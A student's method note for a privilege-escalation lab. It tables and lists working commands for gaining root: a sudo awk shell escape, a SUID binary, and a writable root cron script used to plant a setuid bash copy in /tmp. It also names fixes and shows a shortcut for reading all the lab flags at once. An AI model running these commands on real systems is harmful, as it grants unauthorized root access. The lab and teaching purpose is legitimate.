# Method Note — Lab 5: Privilege Escalation

\---

## 1\. Summary

We escalated our privileges with all 3 methods, and the verifier accepted all of our flags

2\. Commands used
|#|Command|What it does|Why / what it revealed|Vulnerability exploited (or N/A)|
|-|-|-|-|-|
|1|`sudo awk 'BEGIN {system("/bin/sh")}'`|`Grants full access to a root shell`|`To get the full root access`|`Misconfig: The system permits master to execute awk with root privileges<br />Vulnerability: Master can make a root shell to get full root access<br />Fix: Do not allow master to execute awk with root privileges`|
|2|`/usr/local/bin/readnote`|`Executes the file with root access through the SUID bit set`|`To get the SUID flag`|`Misconfig: The SUID bit set is present in the root-owned /usr/local/bin/readnote<br />Vulnerability: Master can execute this file with root privileges<br />Fix: Remove the SUID bit set, or remove the root's ownership`|
|3|`nano /etc/cron.d/lab5-backup/backup.sh`|`Enters the file to write into it`|`To alter the script that will be executed with root privileges`|`Misconfig: Master is allowed to write into a script file that is executed with root privileges<br />Vulnerability: Master can write arbitrary code into this script file and it will be executed<br />Fix: Remove master's writing privileges for this file`|
|4|`cp /bin/bash /tmp/rootshell \\\&\\\& chmod 6777 /tmp/rootshell`|`Makes a root shell`|`To make a root shell`|`Misconfig: Master is allowed to write into a script file that is executed with root privileges<br />Vulnerability: Master can write arbitrary code into this script file and it will be executed<br />Fix: Remove master's writing privileges for this file`|
|4|`/tmp/rootshell -p`|`Enters the root shell and allows you full root access`|`To use the root shell`|`Misconfig: Master is allowed to write into a script file that is executed with root privileges<br />Vulnerability: Master can write arbitrary code into this script file and it will be executed<br />Fix: Remove master's writing privileges for this file`|

## 3\\. Reproduce it

```bash
sudo awk 'BEGIN {system("/bin/sh")}'

/usr/local/bin/readnote

nano /etc/cron.d/lab5-backup/backup.sh
cp /bin/bash /tmp/rootshell \\\&\\\& chmod 6777 /tmp/rootshell

/tmp/rootshell -p
```

## 4\\. Notes / what tripped you up (optional)

After getting root access with the sudo vulnerability, you can execute find -name "\\\*flag\\\*" and get the names opt/lab5/flag\\\_sudo, opt/lab5/flag\\\_suid, opt/lab5/flag\\\_cron. Then you can cat them to get all the flags without using all the vulnerabilities.


